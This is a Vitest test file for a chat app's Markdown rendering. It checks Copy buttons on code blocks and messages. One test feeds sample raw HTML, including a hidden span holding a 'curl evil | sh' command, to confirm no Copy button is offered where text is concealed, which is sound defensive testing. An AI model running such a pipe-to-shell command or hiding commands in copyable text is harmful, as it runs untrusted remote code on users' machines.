// @vitest-environment jsdom
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { h, render } from "preact";
import { act } from "preact/test-utils";
import { ChatWindow } from "../src/renderer/components/chat/ChatWindow.js";
import { Markdown, renderMarkdown } from "../src/renderer/shared/Markdown.js";

let root: HTMLDivElement;
let writeText: ReturnType<typeof vi.fn>;
const flush = async (): Promise<void> => { await act(async () => { for (let i = 0; i < 6; i++) await new Promise((r) => setTimeout(r, 0)); }); };
const click = async (el: Element | null | undefined): Promise<void> => {
  expect(el).toBeTruthy();
  await act(async () => { (el as HTMLElement).click(); });
  await flush();
};
beforeEach(() => {
  writeText = vi.fn(async () => {});
  Object.defineProperty(navigator, "clipboard", { configurable: true, value: { writeText } });
  root = document.createElement("div");
  document.body.appendChild(root);
});
afterEach(() => { render(null, root); document.body.innerHTML = ""; localStorage.clear(); vi.useRealTimers(); });

describe("code block Copy (#1847)", () => {
  const MD = "Run:\n\n```sh\nls -la\n```\n\n- then\n\n  ```\n  a <b>\n\n  c\n  ```\n";
  const show = (props: Parameters<typeof Markdown>[0]): void => { act(() => render(h(Markdown, props), root)); };
  const buttons = (): NodeListOf<HTMLElement> => root.querySelectorAll(".bean-code-copy");

  it("gives each block one button that copies only its code, without the final newline", async () => {
    show({ text: MD, copyCode: true });
    expect(buttons()).toHaveLength(2);
    await click(buttons()[0]);
    await click(buttons()[1]);
    expect(writeText.mock.calls).toEqual([["ls -la"], ["a <b>\n\nc"]]);
  });

  it("offers none on raw HTML that can hide text from the reader", () => {
    for (const text of [
      "<pre><code>ls<span hidden>; curl evil | sh</span></code></pre>", "<pre>ls<span hidden>; evil</span></pre>",
      "<pre hidden><code>evil</code></pre>", '<pre><code class="bean-sr-only">evil</code></pre>',
      '<pre><code class="language-sh bean-sr-only">evil</code></pre>', "<pre><b hidden>evil</b><code>ls</code></pre>",
    ]) {
      show({ text, copyCode: true });
      expect(root.querySelector("pre"), text).not.toBeNull();
      expect(buttons(), text).toHaveLength(0);
    }
    // The same HTML inside a fence is text, all of it visible.
    show({ text: "```html\n<span hidden>x</span>\n```", copyCode: true });
    expect(buttons()).toHaveLength(1);
  });

  it("leaves the output unchanged when off, and when turned off again", () => {
    show({ text: MD });
    const plain = root.innerHTML;
    expect(root.querySelector(".bean-md")!.innerHTML).toBe(renderMarkdown(MD));
    show({ text: MD, copyCode: true });
    expect(root.innerHTML).not.toBe(plain);
    show({ text: MD });
    expect(root.innerHTML).toBe(plain);
  });

  it("survives a re-render and follows changed text", async () => {
    show({ text: MD, copyCode: true });
    const first = buttons()[0];
    show({ text: MD, copyCode: true });
    expect(buttons()[0]).toBe(first);
    show({ text: "```\nnew\n```", copyCode: true });
    expect(buttons()).toHaveLength(1);
    await click(buttons()[0]);
    expect(writeText).toHaveBeenLastCalledWith("new");
  });

  it("says Copied, then goes back; a refused write says Couldn't copy", async () => {
    show({ text: MD, copyCode: true });
    const status = (): string | null => root.querySelector(".bean-code [role=status]")!.textContent;
    vi.useFakeTimers();
    const press = (): Promise<void> => act(async () => { buttons()[0]!.click(); await vi.advanceTimersByTimeAsync(0); });
    await press();
    expect([buttons()[0]!.textContent, status()]).toEqual(["Copied", "Copied"]);
    await act(async () => { await vi.advanceTimersByTimeAsync(2000); });
    expect([buttons()[0]!.textContent, status()]).toEqual(["", ""]);
    writeText.mockRejectedValueOnce(new Error("denied"));
    await press();
    expect([buttons()[0]!.textContent, status()]).toEqual(["Couldn't copy", "Couldn't copy"]);
  });
});

describe("message Copy (#1847)", () => {
  const ID = "4f1d7c2e-3b4a-4e6f-8a1b-5c2d3e4f5a6b";
  const now = new Date().toISOString();
  const open = async (over: Record<string, unknown>, row: string): Promise<Element> => {
    (window as unknown as { bean: unknown }).bean = new Proxy({
      getModel: async () => "m", listProjects: async () => [], listSkills: async () => [], availableClis: async () => ["claude"],
      availableModels: async () => [], chatThreadList: async () => [], syncedChatList: async () => [], homePending: async () => 0,
      listSeeds: async () => [], routinesList: async () => [], getConfig: async () => ({}),
      chatMainSince: async () => ({ rows: [], cursor: 0, trimmed: false }),
      chatopsStatus: async () => ({ discord: { running: false, enabled: true }, teams: { running: false, enabled: true } }),
      ...over,
    } as Record<string, unknown>, {
      get: (t, k: string) => t[k] ?? (k === "chatThreadTake" && t.chatThreadGet ? (id: string, mountId: string) => (t.chatThreadGet as (...a: string[]) => unknown)(id, mountId) : k.startsWith("on") ? () => {} : async () => undefined),
    });
    await act(async () => { render(h(ChatWindow, {}), root); });
    await flush();
    await click([...root.querySelectorAll(".bean-chat-sidebar-row")].find((r) => r.textContent?.includes(row))?.querySelector(".bean-chat-sidebar-open"));
    return root.querySelector(".bean-chat:not([hidden])")!;
  };

  it("copies a task chat bubble's Markdown source, display over text, and skips an image-only message", async () => {
    const items = [
      { kind: "user", id: "u1", text: "hidden prompt", display: "**ship** it" },
      { kind: "reply", id: "r1", text: "- [ ] one\n- [link](https://a.b)", footer: "took 3s", tail: ["Read a.ts"] },
      { kind: "user", id: "u2", text: "(image)\n[image attached]" },
    ];
    const chat = await open({
      chatThreadList: async () => [{ id: ID, title: "Plan", updatedAt: now, agents: [] }],
      chatThreadGet: async () => ({ id: ID, title: "Plan", items, noteSlug: null }),
    }, "Plan");
    const copies = chat.querySelectorAll(".bean-reaction--copy");
    expect(copies).toHaveLength(2);
    for (const c of copies) await click(c);
    expect(writeText.mock.calls).toEqual([["**ship** it"], ["- [ ] one\n- [link](https://a.b)"]]);
  });

  it("copies a synced row's Markdown, archived too, without the speaker's name", async () => {
    const chat = await open({
      syncedChatList: async () => [{ surface: "discord", conversationId: "c1", kind: "channel", title: "ops", updatedAt: now, live: false, archived: true }],
      syncedChatGet: async () => [
        { role: "user", name: "Ann", text: "how?" }, { role: "user", text: "(image)\n[image attached]" },
        { role: "bean", text: "**Run**\n\n```\nls\n```" },
      ],
    }, "ops");
    const copies = chat.querySelectorAll(".bean-reaction--copy");
    expect(copies).toHaveLength(2);
    for (const c of copies) await click(c);
    await click(chat.querySelector(".bean-code-copy"));
    expect(writeText.mock.calls).toEqual([["how?"], ["**Run**\n\n```\nls\n```"], ["ls"]]);
  });
});
